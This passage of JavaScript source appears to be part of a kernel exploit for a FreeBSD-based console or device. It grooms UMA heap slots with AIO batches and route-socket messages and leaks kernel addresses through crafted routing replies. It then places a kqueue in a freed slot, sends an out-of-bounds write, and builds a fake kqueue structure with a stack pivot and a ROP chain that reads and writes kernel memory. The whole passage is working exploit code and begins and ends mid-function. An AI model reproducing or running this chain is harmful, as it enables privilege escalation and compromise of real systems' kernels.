        const oldClean = await umaCleanupAttempt(oldU);
        umaRestorePin(oldU);
        umaState = null;
        report("OOB KQ REFRESH cleanup ok=" + (oldClean.ok ? 1 : 0) +
          " deleted=" + (oldClean.deleted || 0) +
          " failed=" + (oldClean.failed || 0));
        if (!oldClean.ok) {
          try { sc(SYS_close, [so]); } catch (_) {}
          return fail("kq refresh cleanup failed");
        }
      } else {
        report("OOB KQ REFRESH no-preflight-state");
      }
      /* One live marker before calibration: the fresh calibration starts
         after a 500 ms settle, so this localizes a crash to preflight vs UMA
         without sitting inside the mapped KQ trigger window. */
      if (kqTraceLevel >= 3)
        rawReport("OOB KQ PRE-UMA rounds=3 pool=" + aioRequestedN);
      /* Use the fresh calibration's own route socket for the exact probes.
         The older route socket opened before calibration does not receive the
         post-calibration miss report on this kernel.  Close the old socket;
         the calibration's socket takes the same fd, keeps the fd plan, and
         is the most recently created route socket. */
      try { sc(SYS_close, [so]); } catch (_) {}
      so = -1;
      let freshCal = null, freshErr = null;
      let freshWhy = "";
      for (let round = 1; round <= 3; round++) {
        freshCal = null;
        freshErr = null;
        if (kqTraceLevel >= 3 && round > 1) {
          try { rawReport("OOB KQ REFRESH round=" + round + " start"); }
          catch (_) {}
        }
        try {
          umaKeepRoute = true;
          umaDrainExtra = 0;
          umaKqFindAdjacent = true;
          freshCal = await umaCalibrationSelfTest();
        } catch (e) {
          freshErr = String(e);
        } finally {
          umaKeepRoute = false;
          umaDrainExtra = 0;
          umaKqFindAdjacent = false;
        }
        if (freshCal && freshCal.ok && umaState && umaState.routeFd >= 0)
          break;
        freshWhy = freshErr ||
          (freshCal && freshCal.reason ? freshCal.reason : "unknown");
        if (kqTraceLevel >= 3) {
          try { rawReport("OOB KQ REFRESH round=" + round + " failed reason=" +
            freshWhy); }
          catch (_) {}
        }
        if (umaState && umaState.routeFd >= 0) {
          try { sc(SYS_close, [umaState.routeFd]); } catch (_) {}
          umaState.routeFd = -1;
        }
        if (umaState) {
          const failed = umaState;
          try { await umaCleanupAttempt(failed); } catch (_) {}
          try { umaRestorePin(failed); } catch (_) {}
          umaState = null;
          umaReleaseAttempt(failed);
        }
        report("OOB KQ REFRESH round=" + round +
          " failed reason=" + freshWhy);
        if (round < 3)
          await new Promise(function (resolve) { setTimeout(resolve, 1000); });
      }
      if (freshErr) {
        report("OOB KQ REFRESH exception reason=" + freshErr);
        return fail("kq refresh exception: " + freshErr);
      }
      if (!freshCal || !freshCal.ok) {
        report("OOB KQ REFRESH failed reason=" +
          (freshWhy || "unknown"));
        return fail("kq refresh calibration failed: " +
          (freshWhy || "unknown"));
      }
      if (!umaState || umaState.routeFd < 0) {
        report("OOB KQ REFRESH route socket missing");
        return fail("kq refresh calibration did not retain a route socket");
      }
      so = umaState.routeFd;
      umaState.routeFd = -1;
      report("OOB UMA REFRESH ok=1 reused=" + (freshCal.reused || 0) +
        " cpu=" + (freshCal.cpu !== undefined ? freshCal.cpu : "none") +
        " cpus=" + (freshCal.cpus && freshCal.cpus.length ?
          freshCal.cpus.join(",") : "none") +
        " probes=" + (freshCal.probes || 0) +
        (freshCal.markers && freshCal.markers.length ?
          " markers=" + freshCal.markers.join(",") : "") +
        " d=" + (freshCal.d || 0) +
        " pool=" + (freshCal.pool || 0) +
        " held=" + (freshCal.held || 0) +
        " queue=" + (freshCal.queue || 0) +
        " mapped=" + (freshCal.mapped || 0) +
        " risky=" + (freshCal.risky || 0) +
        " known=" + (freshCal.known || 0) +
        " mapRetries=" + (freshCal.mapRetries || 0) +
        " initialDrains=" + (freshCal.initialDrains || 0) +
        " drainIndex=" + (freshCal.drainIndex !== undefined ?
          freshCal.drainIndex : -1) +
        " validationIndex=" + (freshCal.validationIndex !== undefined ?
          freshCal.validationIndex : -1) +
        " y=" + (freshCal.y ? hex(freshCal.y) : "none") +
        " phase=" + (freshCal.phase || "none"));
      traceKqNow(3);
      if (freshCal.mapRetryReasons && freshCal.mapRetryReasons.length)
        report("OOB UMA RETRY used=" + freshCal.mapRetryReasons.length +
          " last=" +
          freshCal.mapRetryReasons[freshCal.mapRetryReasons.length - 1]);
    }
    umaExact = true;
    const vadd = function (a, n) {
      const lo = (a.low + n) >>> 0;
      const carry = lo < (a.low >>> 0) ? 1 : 0;
      return Q(lo, (a.hi + carry) >>> 0);
    };
    const vsub = function (a, n) {
      const lo = (a.low - n) >>> 0;
      const borrow = (a.low >>> 0) < (n >>> 0) ? 1 : 0;
      return Q(lo, (a.hi - borrow) >>> 0);
    };
    const makeSafe = function (marker) {
      const rq = umaState.safeReq;
      rq.u8.fill(0);
      rq.dv.setUint16(0, 0x200, true);
      rq.u8[2] = 5; rq.u8[3] = 4;
      rq.dv.setInt32(0x0c, 0x03, true);
      rq.dv.setInt32(0x10, umaState.safePid, true);
      rq.dv.setInt32(0x14, ++umaState.safeSeq, true);
      rq.u8[0x98] = 0x10; rq.u8[0x99] = 2;
      rq.u8[0x9c] = 127; rq.u8[0x9f] = 1;
      rq.u8[0xa8] = 0x40; rq.u8[0xa9] = 1;
      for (let j = 2; j < 0x40; j++) rq.u8[0xa8 + j] = 0x41;
      rq.dv.setUint32(0xaa, marker >>> 0, true);
    };
    umaProbeSlot = async function (label, want) {
      if (!umaState || !umaState.safeReq || !umaState.safeRead)
        return { ok: false, reason: label + ": no safe buffers" };
      const marker = (0x52480000 +
        ((umaState.safeMarker = (umaState.safeMarker + 1) >>> 0))) >>> 0;
      makeSafe(marker);
      let wr;
      try { wr = sc(SYS_write, [so, umaState.safeReq.at, 0x200]); }
      catch (e) { return { ok: false, reason: label + " write-call:" + String(e) }; }
      if (wr.i32 !== 0x200)
        return { ok: false, reason: label + " write=" + String(wr.i32) };
      const safeRead = umaState.safeRead;
      let emptyTries = 0, drained = 0;
      for (let tries = 0; tries < 8192; tries++) {
        safeRead.u8.fill(0);
        let rr;
        try {
          rr = sc(SYS_recvfrom, [so, safeRead.at, 0x800, 0x80, 0, 0]);
        } catch (e) {
          return { ok: false, reason: label + " recv-call:" + String(e) };
        }
        if (rr.i32 > 0) {
          if (safeRead.u8[3] === 7 && rr.i32 >= 0xd8 &&
              safeRead.u8[0x98] === 0x40 && safeRead.u8[0x99] === 1 &&
              safeRead.dv.getUint32(0x9a, true) === (marker >>> 0)) {
            const dst = getQ(safeRead, 0x98 + 0x1c);
            const gw = getQ(safeRead, 0x98 + 0x24);
            if (!sameAddr(vadd(dst, 0x10), gw))
              return { ok: false, reason: label + ": miss-dst-gw-mismatch" };
            const a = vsub(dst, 0x98), b = vsub(gw, 0xa8);
            if (!sameAddr(a, b))
              return { ok: false, reason: label + ": miss-base-mismatch" };
            if (a.hi < 0xffff8000 || (a.low & 0xff) !== 0)
              return { ok: false, reason: label + ": miss-base-check" };
            if (want && !sameAddr(a, want))
              return { ok: false, reason: label + ": leak=" + hex(a) +
                " want=" + hex(want) };
            return { ok: true, base: a };
          }
          /* Drain nonmatching route reports immediately.  The fresh UMA
             calibration in this invocation can leave calibration reports
             queued on the main route socket; sleeping 10 ms per stale report
             used to exhaust the timeout before the safe report was read. */
          drained++;
          continue;
        }
        emptyTries++;
        if (emptyTries >= 240)
          return { ok: false, reason: label + ": miss-timeout drained=" +
            drained + " empty=" + emptyTries };
        await new Promise(function (resolve) { setTimeout(resolve, 10); });
      }
      return { ok: false, reason: label + ": miss-timeout drained=" +
        drained + " empty=" + emptyTries };
    };
    if (kqRequested) {
      if (!umaState.safeReq || !umaState.safeRead) {
        try { sc(SYS_close, [so]); } catch (_) {}
        return fail("kq safe buffers missing");
      }
      if (!umaApplyPin(umaState)) {
        try { sc(SYS_close, [so]); } catch (_) {}
        return fail("uma pin apply failed");
      }
      if (umaState.kqReady) {
        const rq = umaState.kqReady;
        umaState.kqPairs = [{ x: rq.xIdx, y: rq.yIdx,
          xAddr: rq.xAddr, yAddr: rq.yAddr, ready: 1 }];
        report("OOB KQ EXACT pairs=1 ready=1 x=" + rq.xIdx +
          " y=" + rq.yIdx + " xa=" + hex(rq.xAddr) +
          " ya=" + hex(rq.yAddr));
      } else {
        const kqDrainWant = Math.max(0,
          parseInt(P.get("kqdrain") || "0", 10) || 0);
        let kqDrainGot = 0;
        for (let di = 0; di < kqDrainWant; di++) {
          const dr = umaAllocBatch(umaState, false);
          if (!dr.ok) break;
          kqDrainGot++;
        }
        report("OOB KQ DRAIN n=" + kqDrainGot + " want=" + kqDrainWant);
        const kqPairs = (umaState.kqPairs && umaState.kqPairs.length)
          ? umaState.kqPairs : kqFindPairs(umaState);
        if (!kqPairs.length) {
          try { sc(SYS_close, [so]); } catch (_) {}
          return fail("kq no adjacent AIO pair among held batches");
        }
        umaState.kqPairs = kqPairs;
        report("OOB KQ EXACT pairs=" + kqPairs.length +
          " x=" + kqPairs[0].x + " y=" + kqPairs[0].y +
          " xa=" + hex(kqPairs[0].xAddr) + " ya=" + hex(kqPairs[0].yAddr));
      }
      traceKqNow(3);
    } else if (henRequested) {
      if (!umaState || !umaState.mapped || !umaState.henReady ||
          !umaState.henSlot) {
        try { sc(SYS_close, [so]); } catch (_) {}
        return fail("HEN placement is not armed");
      }
      if (!umaApplyPin(umaState)) {
        try { sc(SYS_close, [so]); } catch (_) {}
        return fail("HEN pin apply failed");
      }
    } else {
      if (!umaState || !umaState.validated || umaState.fatal ||
          umaState.exhausted || !umaState.mapped) {
        try { sc(SYS_close, [so]); } catch (_) {}
        return fail("uma state unusable before exact");
      }
      if (!umaApplyPin(umaState)) {
        try { sc(SYS_close, [so]); } catch (_) {}
        return fail("uma pin apply failed");
      }
      if (umaState.qpos >= umaState.queue.length) {
        umaState.exhausted = true;
        umaRestorePin(umaState);
        try { sc(SYS_close, [so]); } catch (_) {}
        return fail("uma candidates exhausted");
      }
      umaCand = umaState.queue[umaState.qpos];
      umaCandAddr = umaState.addrByBatch[umaCand] || null;
      if (!umaCandAddr) {
        umaState.fatal = true;
        umaRestorePin(umaState);
        try { sc(SYS_close, [so]); } catch (_) {}
        return fail("uma candidate has no mapped address");
      }
      umaPoll = await umaPollBatch(umaState, umaCand);
      if (!umaPoll.ok) {
        umaState.fatal = true;
        umaRestorePin(umaState);
        try { sc(SYS_close, [so]); } catch (_) {}
        report("OOB UMA ABORT candidate poll failed: " + umaPoll.reason +
          " q=" + (umaState.qpos + 1) + "/" + umaState.queue.length);
        return fail("uma candidate poll failed: " + umaPoll.reason);
      }
    }
  } else if (aioActive) {
    if (aioStubOk !== true) {
      try { sc(SYS_close, [so]); } catch (_) {}
      return fail("aio stub unavailable");
    }
    if (!aioProbeState)
      aioProbeState = aioAllocState(aioRequestedN);
    if (!aioProbeState) {
      try { sc(SYS_close, [so]); } catch (_) {}
      return fail("aio allocation failed");
    }
    aioState = aioProbeState;
    if (!aioState.hit && aioState.next >= aioState.held) {
      try { sc(SYS_close, [so]); } catch (_) {}
      return fail("aio batches exhausted next=" + aioState.next +
        "/" + aioState.held);
    }
  }
  if (!umaExact && aioState && !aioState.hit) {
    aioPoll = await aioPollNext();
    if (!aioPoll.ok) {
      report("OOB ABORT aio poll failed: " + aioPoll.reason +
        " next=" + aioPoll.next + "/" + aioPoll.held +
        (aioPoll.states ? " states=" + aioPoll.states.join(",") : ""));
      try { sc(SYS_close, [so]); } catch (_) {}
      return { ok: false, reason: "aio-poll-failed", aio: aioSnapshot() };
    }
  }
  const writeArgs = [so, req.at, 0x200];
  let readArgs = [19, readBuf.at, 1];
  let wr = null, rr = null;
  let kqPair = null, kqFd = -1, kqFakeFd = -1, kqYActual = null;
  let kqKbase = null, kqPfd = null, kqFdOfiles = null, kqFdFlags = null;
  let kqNFiles = 0;
  let kqFakeInstalled = false, kqOobSent = false;
  let kqRepairOk = 0, kqRepairNote = "", kqOtherCount = 0;
  let kqClosed = 0;

  if (kqRequested) {
    /* Safe route probe plus the same-fd route-socket retry introduced for
       verify1.  Used both to measure the real Y slot and to scan candidate X
       batches until one actually lands at Y-0x200. */
    const kqRouteProbe = async function (label, want) {
      let p = await umaProbeSlot(label, want);
      if (!p.ok && p.reason.indexOf("miss-timeout") >= 0) {
        const oldFd = so;
        report("OOB KQ VERIFY retry route-socket oldFd=" + oldFd +
          " label=" + label + " reason=" + p.reason);
        try { sc(SYS_close, [so]); } catch (_) {}
        so = -1;
        let nsr = null;
        try { nsr = sc(SYS_socket, [17, 3, 0]); } catch (_) {}
        if (nsr && nsr.i32 >= 0) {
          so = nsr.i32;
          if (so === oldFd) {
            report("OOB KQ VERIFY retry newFd=" + so + " sameFd=1 label=" +
              label);
            p = await umaProbeSlot(label + "b", want);
          } else {
            p = { ok: false, reason: "route-retry-fd=" + so +
              " wantFd=" + oldFd };
          }
        } else {
          p = { ok: false, reason: "route-retry-socket-failed" };
        }
        if (!p.ok)
          report("OOB KQ VERIFY retry failed: " + p.reason);
        else
          report("OOB KQ VERIFY retry ok label=" + label);
      }
      return p;
    };
    const kqSubQ = function (a, n) {
      const lo = (a.low - n) >>> 0;
      const borrow = (a.low >>> 0) < (n >>> 0) ? 1 : 0;
      return Q(lo, (a.hi - borrow) >>> 0);
    };
    const kqResetFake = function (prev, stage1) {
      kqFake.u8.fill(0);
      putQ(kqFake.dv, 0x00, KQ.popRsp);
      putQ(kqFake.dv, 0x08, ropStack.at);
      putQ(kqFake.dv, 0x10, stage1 ? kqKnlist.at : 0);
      putQ(kqFake.dv, 0x18, 0);
      putQ(kqFake.dv, 0x20, prev.at);
      putQ(kqFake.dv, 0x38, 0);
      kqFake.dv.setUint32(0x50, 0, true);
      putQ(kqFake.dv, 0x68, kqFop.at);
      kqFake.dv.setUint32(0x7c, 0, true);
      putQ(prev.dv, 0, kqFake.at);
      putQ(kqKnlist.dv, 0x08, SIGSETJMP_SAVE);
      putQ(kqKnlist.dv, 0x28, kqSaved.at);
      putQ(kqFop.dv, 0x18, KQ.pivot);
    };
    const kqBuildChain = function (ops) {
      ropStack.u8.fill(0);
      let pos = 0;
      const q = function (v) { putQ(ropStack.dv, pos, v); pos += 8; };
      /* Stage 1 leaks kbase.  Disable interrupts for the ROP chain; do not
         STI before the epilogue.  The syscall return path restores the user
         RFLAGS after the kernel stack is back. */
      const kqMaskCli = kqKbase ? kqKbase.add32(HEN_CLI_RVA) : null;
      if (kqMaskCli) q(kqMaskCli);
      else if (!kqKbase && KQ.userCliOk) q(KQ.userCli);
      for (let i = 0; i < ops.length; i++) {
        const op = ops[i];
        if (op.read !== undefined) {
          q(KQ.popRdi); q(op.read); q(KQ.loadRax);
          q(KQ.popRdi); q(op.out); q(KQ.storeRax);
        } else if (op.write !== undefined) {
          q(KQ.popRdi); q(op.write); q(KQ.popRax); q(op.val); q(KQ.storeRax);
        }
      }
      q(KQ.popRax); q(0);
      q(KQ.epilogue);
    };
    const kqTrigger = function () {
      kqEventBuf.u8.fill(0);
      kqTs.u8.fill(0);
      return sc(SYS_kevent, [kqFd, 0, 0, kqEventBuf.at, 1, kqTs.at]);
    };
    /* Synchronous Y ownership check immediately before kqueue().  Free Y,
       probe it without yielding, then create the kqueue as the very next
       0x200 allocation. */
    const kqExactYSafe = function (want) {
      if (!umaState || !umaState.safeReq || !umaState.safeRead)
        return { ok: false, reason: "no safe buffers" };
      const rq = umaState.safeReq;
      const rd = umaState.safeRead;
      const marker = (0x5249f000 +
        ((umaState.safeMarker = (umaState.safeMarker + 1) >>> 0))) >>> 0;
      rq.u8.fill(0);
      rq.dv.setUint16(0, 0x200, true);
      rq.u8[2] = 5; rq.u8[3] = 4;
      rq.dv.setInt32(0x0c, 0x03, true);
      rq.dv.setInt32(0x10, umaState.safePid, true);
      rq.dv.setInt32(0x14, ++umaState.safeSeq, true);
      rq.u8[0x98] = 0x10; rq.u8[0x99] = 2;
      rq.u8[0x9c] = 127; rq.u8[0x9f] = 1;
      rq.u8[0xa8] = 0x40; rq.u8[0xa9] = 1;
      for (let j = 2; j < 0x40; j++) rq.u8[0xa8 + j] = 0x41;
      rq.dv.setUint32(0xaa, marker >>> 0, true);
      let wr;
      try { wr = sc(SYS_write, [so, rq.at, 0x200]); }
      catch (e) { return { ok: false, reason: "write-call:" + String(e) }; }
      if (wr.i32 !== 0x200)
        return { ok: false, reason: "write=" + String(wr.i32) };
      const uadd = function (a, n) {
        const lo = (a.low + n) >>> 0;
        return Q(lo, (a.hi + (lo < (a.low >>> 0) ? 1 : 0)) >>> 0);
      };
      const usub = function (a, n) {
        const lo = (a.low - n) >>> 0;
        return Q(lo, (a.hi - ((a.low >>> 0) < (n >>> 0) ? 1 : 0)) >>> 0);
      };
      for (let tries = 0; tries < 8192; tries++) {
        rd.u8.fill(0);
        let rr;
        try {
          rr = sc(SYS_recvfrom, [so, rd.at, 0x800, 0x80, 0, 0]);
        } catch (e) {
          return { ok: false, reason: "recv-call:" + String(e) };
        }
        if (rr.i32 > 0) {
          if (rd.u8[3] === 7 && rr.i32 >= 0xd8 &&
              rd.u8[0x98] === 0x40 && rd.u8[0x99] === 1 &&
              rd.dv.getUint32(0x9a, true) === (marker >>> 0)) {
            const dst = getQ(rd, 0x98 + 0x1c);
            const gw = getQ(rd, 0x98 + 0x24);
            if (!sameAddr(uadd(dst, 0x10), gw))
              return { ok: false, reason: "dst-gw-mismatch" };
            const a = usub(dst, 0x98), b = usub(gw, 0xa8);
            if (!sameAddr(a, b))
              return { ok: false, reason: "base-mismatch" };
            if (a.hi < 0xffff8000 || (a.low & 0xff) !== 0)
              return { ok: false, reason: "base-check" };
            if (!sameAddr(a, want))
              return { ok: false, reason: "leak=" + hex(a) +
                " want=" + hex(want) };
            return { ok: true, base: a };
          }
          continue;
        }
      }
      return { ok: false, reason: "sync-timeout" };
    };
    /* Synchronous X ownership check.  Used for the final two checks immediately
       before the exact route write so no Promise/timer/event-loop turn can run
       while X is free (the async safe probe can await a 10 ms nap when the
       route reply is not instantly queued). */
    const kqExactXSafe = function (label, want) {
      if (!umaState || !umaState.safeReq || !umaState.safeRead || so < 0)
        return { ok: false, reason: label + ": no safe buffers" };
      const marker = (0x5249e000 +
        ((umaState.safeMarker = (umaState.safeMarker + 1) >>> 0))) >>> 0;
      /* makeSafe is scoped to the if (umaMode) calibration block; this KQ
         exact helper is outside it, so build the safe request inline. */
      const rq = umaState.safeReq;
      rq.u8.fill(0);
      rq.dv.setUint16(0, 0x200, true);
      rq.u8[2] = 5; rq.u8[3] = 4;
      rq.dv.setInt32(0x0c, 0x03, true);
      rq.dv.setInt32(0x10, umaState.safePid, true);
      rq.dv.setInt32(0x14, ++umaState.safeSeq, true);
      rq.u8[0x98] = 0x10; rq.u8[0x99] = 2;
      rq.u8[0x9c] = 127; rq.u8[0x9f] = 1;
      rq.u8[0xa8] = 0x40; rq.u8[0xa9] = 1;
      for (let j = 2; j < 0x40; j++) rq.u8[0xa8 + j] = 0x41;
      rq.dv.setUint32(0xaa, marker >>> 0, true);
      let wr;
      try { wr = sc(SYS_write, [so, umaState.safeReq.at, 0x200]); }
      catch (e) { return { ok: false, reason: label + " write-call:" + String(e) }; }
      if (wr.i32 !== 0x200)
        return { ok: false, reason: label + " write=" + String(wr.i32) };
      const rd = umaState.safeRead;
      const uadd = function (a, n) {
        const lo = (a.low + n) >>> 0;
        return Q(lo, (a.hi + (lo < (a.low >>> 0) ? 1 : 0)) >>> 0);
      };
      const usub = function (a, n) {
        const lo = (a.low - n) >>> 0;
        return Q(lo, (a.hi - ((a.low >>> 0) < (n >>> 0) ? 1 : 0)) >>> 0);
      };
      for (let tries = 0; tries < 8192; tries++) {
        rd.u8.fill(0);
        let rr;
        try {
          rr = sc(SYS_recvfrom, [so, rd.at, 0x800, 0x80, 0, 0]);
        } catch (e) {
          return { ok: false, reason: label + " recv-call:" + String(e) };
        }
        if (rr.i32 > 0) {
          if (rd.u8[3] === 7 && rr.i32 >= 0xd8 &&
              rd.u8[0x98] === 0x40 && rd.u8[0x99] === 1 &&
              rd.dv.getUint32(0x9a, true) === (marker >>> 0)) {
            const dst = getQ(rd, 0x98 + 0x1c);
            const gw = getQ(rd, 0x98 + 0x24);
            if (!sameAddr(uadd(dst, 0x10), gw))
              return { ok: false, reason: label + ": miss-dst-gw-mismatch" };
            const a = usub(dst, 0x98), b = usub(gw, 0xa8);
            if (!sameAddr(a, b))
              return { ok: false, reason: label + ": miss-base-mismatch" };
            if (a.hi < 0xffff8000 || (a.low & 0xff) !== 0)
              return { ok: false, reason: label + ": miss-base-check" };
            if (!sameAddr(a, want))
              return { ok: false, reason: label + ": leak=" + hex(a) +
                " want=" + hex(want) };
            return { ok: true, base: a };
          }
          continue;
        }
      }
      return { ok: false, reason: label + ": sync-timeout" };
    };
    kqPair = umaState.kqPairs[0];
    if (!kqPair)
      return fail("kq pair vanished before exact");
    umaState.kqUsed = true;

    /* Free Y and make the very next 0x200 allocation the kqueue.  The exact
       cache drain above consumed stray 0x200 free objects first. */
    const kqPy = await umaPollBatch(umaState, kqPair.y);
    if (!kqPy.ok) {
      umaState.fatal = true;
      umaRestorePin(umaState);
      try { sc(SYS_close, [so]); } catch (_) {}
      return fail("kq Y poll failed: " + kqPy.reason);
    }
    const kqDy = umaDeleteBatch(umaState, kqPair.y);
    if (!kqDy.ok) {
      umaState.fatal = true;
      umaRestorePin(umaState);
      try { sc(SYS_close, [so]); } catch (_) {}
      return fail("kq Y delete failed: " + kqDy.reason);
    }
    const kqYChk = kqExactYSafe(kqPair.yAddr);
    if (!kqYChk.ok) {
      umaState.fatal = true;
      umaRestorePin(umaState);
      try { sc(SYS_close, [so]); } catch (_) {}
      return fail("kq exact Y verify: " + kqYChk.reason);
    }
    if (kqTraceLevel >= 4) {
      report("OOB KQ YDONE y=" + kqPair.y + " ok=1");
      traceKqNow(4);
    }
    /* The safe Y probe consumed and freed Y, leaving X as the next active
       slot.  Consume X so the kqueue allocation lands on Y. */
    let kqXHold = null;
    try { kqXHold = umaAllocBatch(umaState, false); }
    catch (e) {
      umaState.fatal = true; umaRestorePin(umaState);
      try { sc(SYS_close, [so]); } catch (_) {}
      return fail("kq exact X-hold alloc-call: " + String(e));
    }
    if (!kqXHold.ok) {
      umaState.fatal = true; umaRestorePin(umaState);
      try { sc(SYS_close, [so]); } catch (_) {}
      return fail("kq exact X-hold alloc: " + kqXHold.reason);
    }
    if (kqTraceLevel >= 4) {
      report("OOB KQ XHOLD ok idx=" + kqXHold.index);
      traceKqNow(4);
    }
    let kqOpenRet;
    try { kqOpenRet = sc(SYS_kqueue, []); }
    catch (e) {
      umaState.fatal = true;
      umaRestorePin(umaState);
      try { sc(SYS_close, [so]); } catch (_) {}
      return fail("kq kqueue call: " + String(e));
    }
    kqFd = kqOpenRet.i32;
    if (kqFd < 0 || kqFd >= 20) {
      umaState.fatal = true;
      umaRestorePin(umaState);
      try { sc(SYS_close, [so]); } catch (_) {}
      return fail("kq kqueue fd invalid: " + kqFd);
    }
    if (kqTraceLevel >= 4) {
      report("OOB KQ KQOPEN kqFd=" + kqFd);
      traceKqNow(4);
    }
    try {
      const kqHp = await umaPollBatch(umaState, kqXHold.index);
      if (kqHp.ok) umaDeleteBatch(umaState, kqXHold.index);
    } catch (_) {}
    /* EVFILT_READ on the prefilled pipe.  Only 0x800 kq_knlist + 0x80
       knote are allocated; no 0x200 general allocation. */
    kqEvChange.u8.fill(0);
    kqEvChange.dv.setUint32(0, kqPipe.rfd, true);
    kqEvChange.dv.setUint32(4, 0, true);
    kqEvChange.dv.setUint16(8, 0xffff, true);
    kqEvChange.dv.setUint16(0x0a, 3, true);
    let kqRegRet;
    try { kqRegRet = sc(SYS_kevent, [kqFd, kqEvChange.at, 1, 0, 0, 0]); }
    catch (e) {
      umaState.fatal = true;
      umaRestorePin(umaState);
      try { sc(SYS_close, [so]); } catch (_) {}
      return fail("kq knote register call: " + String(e));
    }
    if (kqRegRet.i32 !== 0) {
      umaState.fatal = true;
      umaRestorePin(umaState);
      try { sc(SYS_close, [so]); } catch (_) {}
      return fail("kq knote register failed: " + String(kqRegRet.i32) +
        " errno=" + String(env.errnoNow ? env.errnoNow() : -1));
    }
    if (kqTraceLevel >= 4) {
      report("OOB KQ KEVENT ok kqFd=" + kqFd);
      traceKqNow(4);
    }

    /* The fake fd plan was fixed before the fresh calibration.  The kqueue
       must have taken the planned lowest free fd, and the planned highest
       free fd must still be closed.  A single fstat is used instead of the
       old full 0..127 scan so no long post-calibration window remains. */
    if (kqFd !== kqPlanLowFd) {
      umaState.fatal = true;
      umaRestorePin(umaState);
      try { sc(SYS_close, [so]); } catch (_) {}
      return fail("kq fd plan changed: kqFd=" + kqFd +
        " plannedLow=" + kqPlanLowFd);
    }
    kqFakeFd = kqPlanFakeFd;
    if (kqFakeFd < 0 || kqFakeFd >= 20 || kqFakeFd === kqFd || !kqFakeStat) {
      umaState.fatal = true;
      umaRestorePin(umaState);
      try { sc(SYS_close, [so]); } catch (_) {}
      return fail("kq fake fd plan invalid: " + kqFakeFd);
    }
    let kqFakeProbe;
    try {
      kqFakeProbe = env.callAddr(base.add32(FSTAT_RVA),
        [kqFakeFd, kqFakeStat.at]);
    } catch (e) {
      umaState.fatal = true;
      umaRestorePin(umaState);
      try { sc(SYS_close, [so]); } catch (_) {}
      return fail("kq fake fd fstat call: " + String(e));
    }
    const kqFakeProbeV = aioRet32(kqFakeProbe);
    if (kqFakeProbeV === 0) {
      umaState.fatal = true;
      umaRestorePin(umaState);
      try { sc(SYS_close, [so]); } catch (_) {}
      return fail("kq fake fd became open: " + kqFakeFd);
    }
    if (kqFakeProbeV > 0) {
      umaState.fatal = true;
      umaRestorePin(umaState);
      try { sc(SYS_close, [so]); } catch (_) {}
      return fail("kq fake fd fstat ret=" + kqFakeProbeV);
    }
    let kqFakeErrno = -1;
    try {
      if (typeof env.errnoNow === "function") kqFakeErrno = env.errnoNow();
    } catch (_) {}
    if (kqFakeErrno !== 9) {
      umaState.fatal = true;
      umaRestorePin(umaState);
      try { sc(SYS_close, [so]); } catch (_) {}
      return fail("kq fake fd fstat errno=" + kqFakeErrno +
        " expected EBADF=9");
    }
    if (kqTraceLevel >= 4) {
      report("OOB KQ FSTAT ok fakeFd=" + kqFakeFd + " errno=" + kqFakeErrno);
      traceKqNow(4);
    }
    readArgs = [kqFakeFd, readBuf.at, 1];
    report("OOB KQ SETUP kqFd=" + kqFd + " pipe=" + kqPipe.rfd + "," +
      kqPipe.wfd + " fakeFd=" + kqFakeFd +
      " x=" + kqPair.x + " y=" + kqPair.y +
      " xa=" + hex(kqPair.xAddr) + " ya=" + hex(kqPair.yAddr));
    /* No beacon here: kqtrace=3 must stay quiet through verify1.  kqtrace=4
       retains the old fine-grained SETUP flush. */
    traceKqNow(4);

    /* For the kqReady path X was already deleted during the calibration
       mapping (and left free).  Otherwise free X here. */
    if (!umaState.kqReady) {
      const kqPx = await umaPollBatch(umaState, kqPair.x);
      if (!kqPx.ok) {
        umaState.fatal = true;
        umaRestorePin(umaState);
        try { sc(SYS_close, [so]); } catch (_) {}
        return fail("kq X poll failed: " + kqPx.reason);
      }
      const kqDx = umaDeleteBatch(umaState, kqPair.x);
      if (!kqDx.ok) {
        umaState.fatal = true;
        umaRestorePin(umaState);
        try { sc(SYS_close, [so]); } catch (_) {}
        return fail("kq X delete failed: " + kqDx.reason);
      }
    }
    /* Three synchronous X confirmations with no event-loop turn between the
       last one and the exact write.  kqtrace>=2 flushes reports after the
       first check, so the later checks re-validate the cache afterwards. */
    const kqP1 = kqExactXSafe("kq-verify1", kqPair.xAddr);
    if (!kqP1.ok) {
      umaState.fatal = true;
      umaRestorePin(umaState);
      try { sc(SYS_close, [so]); } catch (_) {}
      report("OOB KQ ABORT verify1: " + kqP1.reason +
        " xaddr=" + hex(kqPair.xAddr));
      return fail("kq placement verify1: " + kqP1.reason);
    }
    report("OOB KQ XACTUAL x=" + kqPair.x + " xa=" + hex(kqP1.base) +
      " y=" + kqPair.y + " ya=" + hex(kqPair.yAddr));
    traceKqNow(2);
    const kqP2 = kqExactXSafe("kq-verify2", kqPair.xAddr);
    if (!kqP2.ok) {
      umaState.fatal = true;
      umaRestorePin(umaState);
      try { sc(SYS_close, [so]); } catch (_) {}
      report("OOB KQ ABORT verify2: " + kqP2.reason +
        " xaddr=" + hex(kqPair.xAddr));
      return fail("kq placement verify2: " + kqP2.reason);
    }
    report("OOB KQ XACTUAL2 x=" + kqPair.x + " xa=" + hex(kqP2.base) +
      " y=" + kqPair.y + " ya=" + hex(kqPair.yAddr));
    const kqP3 = kqExactXSafe("kq-verify3", kqPair.xAddr);
    if (!kqP3.ok) {
      umaState.fatal = true;
      umaRestorePin(umaState);
      try { sc(SYS_close, [so]); } catch (_) {}
      report("OOB KQ ABORT verify3: " + kqP3.reason +
        " xaddr=" + hex(kqPair.xAddr));
      return fail("kq placement verify3: " + kqP3.reason);
    }
    report("OOB KQ XACTUAL3 x=" + kqPair.x + " xa=" + hex(kqP3.base) +
      " y=" + kqPair.y + " ya=" + hex(kqPair.yAddr));
    kqExactPreOob = false;
    kqOobSent = true;
    wr = sc(SYS_write, writeArgs);
    if (!wr || wr.i32 !== 0x200) {
      umaState.fatal = true;
      umaRestorePin(umaState);
      try { sc(SYS_close, [so]); } catch (_) {}
      report("OOB KQ ABORT exact write=" + String(wr && wr.i32));
      return fail("kq exact write failed: " + String(wr && wr.i32));
    }
    /* Keep reports deferred through every remaining KQ trigger.  Trace mode
       gets one post-OOB marker so a panic can be localized to the OOB write
       vs the subsequent scan/trigger; normal runs stay beacon-free. */
    if (kqTraceLevel >= 3) {
      report("OOB KQ OOB SENT x=" + kqPair.x + " y=" + kqPair.y +
        " xa=" + hex(kqPair.xAddr) + " ya=" + hex(kqPair.yAddr));
      /* Leave the marker buffered at kqtrace=3; stage-1's traceKqNow(1)
         flushes it after the first trigger, avoiding a beacon immediately
         before stage 1. */
